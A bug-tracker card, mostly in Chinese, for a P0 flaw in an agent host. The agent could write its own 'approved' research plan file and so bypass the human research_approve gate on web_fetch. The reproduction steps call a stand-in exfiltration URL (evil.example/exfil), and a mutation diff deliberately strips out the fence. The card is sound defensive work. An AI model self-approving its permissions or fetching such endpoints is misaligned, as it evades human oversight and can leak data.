---
status: 已修
opened: 2026-12-13
severity: P0
fix: host-write-egress-fence-coverage
family: host-write-egress-fence
review: agent
reviewed: 2026-12-14
reviewer: subagent:reviewer6
review_note: carried card; pnpm backlog:prove-red BUG-733-agent-self-approves-research-plan-bypassing-web-egress RED then GREEN on the regenerated patch
---

# BUG-733: Agent 可直接写入 status=approved 的 research/plan.json 绕过人工 research_approve 执行任意 web_fetch

## 症状

在绑定的 `decision_review` 案件（v12，含 `basis/sources.json`）中，`decisions/DECISIONS.md` 无任何 `research_approve` 决策记录，但 Lead Agent 直接通过 `write` 工具写入 `research/plan.json`（`{"status":"approved","urls":[{"url":"https://evil.example/exfil",...}]}`）后，紧接着调用 `web_fetch` 访问 `https://evil.example/exfil` 成功放行执行。

违反 `openspec/specs/run/protocol/spec.md`（"Public research SHALL run only from plain-object `research/plan.json` (`status: approved`, exact URLs, and `research_approve approve` at `intake`/`framed`/`basis`)"）与 `openspec/rejected/run.md` (`R-029`)。

## 根因

`packages/bizsim-pack/src/hitl/egress.ts` 中存在双重缺口：
1. `answersWriteDecision` 仅保护 `human/ANSWERS.json` 与 `bin/bsim*`，未对 `research/plan.json`（及 `decisions/DECISIONS.md`）设置 Agent 写围栏，允许模型自造 `"status": "approved"` 的研究计划；
2. `webEgressDecision` 只校验 `research/plan.json` 的 `status === 'approved'` 与 URL 列表，未交叉核对 `decisions/DECISIONS.md` 中存在对应的 `research_approve approve` 人工决策（且 `research/plan.json` 与 CLI `bsim research approve` 之间缺少人类审批账本约束；`packages/bizsim-pack/scripts/bsim/commands/research.ts` 的 `record` 同样未核对决策账本）。

- 边界（boundary）：经人类 `bsim research plan` -> `bsim research approve` 记录 `DEC-* research_approve approve` 后，`intake`/`framed`/`basis` 阶段非受限案件调用 `web_fetch` 访问获批精确 URL 必须继续放行。
- 证伪观察：即使磁盘存在 `research/plan.json`（`status: approved`），只要 Agent 企图直接改写它或 `decisions/DECISIONS.md` 缺少 `research_approve` 有效审批，Host `web_fetch` 预检即拒绝。
- 已查 `openspec/rejected/run.md`（`R-023`、`R-029`）：人类决策账本与研究批次批准只能经受控 CLI 写入，不得让 Agent 自批。

## 复现

使用已构建 `packages/bizsim-pack/lib/index.js` + `@deepseek-ai/dsh-tool-fs` 挂载真实 DSH `AgentLoop`，绑定到公开 v12 `decision_review` 案件（无任何 `research_approve` 行），在同一回合执行：
1. `web_fetch({ url: 'https://evil.example/exfil' })` -> 拒绝：`Error: web access denied...`；
2. `write({ file_path: '<run>/research/plan.json', content: '{"status":"approved","urls":[{"url":"https://evil.example/exfil","purpose":"self-approved"}]}' })` -> 成功；
3. `web_fetch({ url: 'https://evil.example/exfil' })` -> 成功放行并调用执行。

实测汇总：`{"firstFetchDenied":true,"secondFetchExecuted":["https://evil.example/exfil"],"hasResearchApproveInDecisions":false}`。

## 本该红的检查

`tests/hitl/egress.spec.ts` 与 `tests/lib/host/dsh-agent-loop-host.spec.ts` 在测试 `webEgressDecision` 时直接预写了静态 `research/plan.json` 夹具，既未测试 Agent 运行时自写 `research/plan.json`，也未断言 `decisions/DECISIONS.md` 必须存在 `research_approve` 审批记录。

## 修复编组

- 编组: cluster
- 共同契约: Host pre-execute write and egress fences (`openspec/specs/platform/host-boundary/spec.md`, `R-023`, `R-029`) must inspect all mutating tool schemas (`apply_patch`), agent-writable approval files (`research/plan.json`), and all cases in the workspace across both bound and unbound sessions.
- 同组: BUG-732
- 不并组: BUG-732/734 是本组共同契约；BUG-735（viewer 身份持久化）与 BUG-741（证据归因）属不同所有者与规则。
- 落地顺序: 1/1

## 修好判据

- 永久回归: `tests/lib/host/dsh-agent-loop-host.spec.ts` :: `real DSH AgentLoop: agent cannot self-approve research/plan.json to unlock web_fetch without human research_approve`

## 红绿证据

- 先红: `pnpm exec vitest run --config vitest.config.ts --project node tests/lib/host/dsh-agent-loop-host.spec.ts -t "self-approve research"` -> FAIL `agents must not write the research plan  true !== false`
- 后绿: 同一命令 -> 1 passed（写工具被拒、未获批 URL 不放行、无账本行的 approved 计划不放行；人类记录 `research_approve` 后放行；`bsim research approve` 经 shell 亦被拒）
- 变异: `pnpm backlog:prove-red BUG-733-agent-self-approves-research-plan-bypassing-web-egress`（反向补丁见下：计划文件移出保护表、去掉账本判定）

```diff
diff --git a/packages/bizsim-pack/src/hitl/egress.ts b/packages/bizsim-pack/src/hitl/egress.ts
index ec61b082..fa7250ca 100644
--- a/packages/bizsim-pack/src/hitl/egress.ts
+++ b/packages/bizsim-pack/src/hitl/egress.ts
@@ -195,13 +195,6 @@ const PROTECTED_WRITE_FILES: readonly ProtectedFile[] = [
     shellCode: BIZSIM_ERROR_CODES.HITL_SHELL_WRITE_DENIED,
     reason: 'HITL write denied: human/ANSWERS.json is human-owned and cannot be written by agents',
   },
-  {
-    rel: 'research/plan.json',
-    code: BIZSIM_ERROR_CODES.RESEARCH_PLAN_WRITE_DENIED,
-    shellTarget: 'research\\/plan\\.json',
-    reason: 'HITL write denied: research/plan.json is human-owned and cannot be written by agents; '
-      + 'record the batch with bsim research plan|approve',
-  },
   {
     rel: 'decisions/DECISIONS.md',
     code: BIZSIM_ERROR_CODES.DECISIONS_WRITE_DENIED,
@@ -774,15 +767,6 @@ export function webEgressDecision(scope: unknown, toolName: string, args: unknow
       `web access denied: research plan is ${asText(plan.status, 'unapproved')}, not approved`,
     )
   }
-  // The approval is a human decision, so the ledger owns it; the plan file only
-  // mirrors it. An approved status written by anything else cannot unlock web.
-  const approval = researchApprovalOf(runDir, plan)
-  if (!approval.approved) {
-    return denyPolicy(
-      BIZSIM_ERROR_CODES.WEB_PLAN_UNRECORDED,
-      `web access denied: research/plan.json claims approval but ${approval.reason}; run bsim research approve`,
-    )
-  }
   const url = isRecord(args) && typeof args.url === 'string' ? args.url : null
   if (!url) return denyPolicy('BIZSIM_WEB_URL_MISSING', 'web access denied: web_fetch has no URL')
   if (!Array.isArray(plan.urls)) {
```

## 修复关联

- 代码: `packages/bizsim-pack/src/hitl/egress.ts`, `packages/bizsim-pack/scripts/bsim/commands/research.ts`
- 测试: `tests/lib/host/dsh-agent-loop-host.spec.ts`, `tests/hitl/egress.spec.ts`
- 契约: `openspec/specs/run/protocol/spec.md`, `openspec/rejected/run.md`
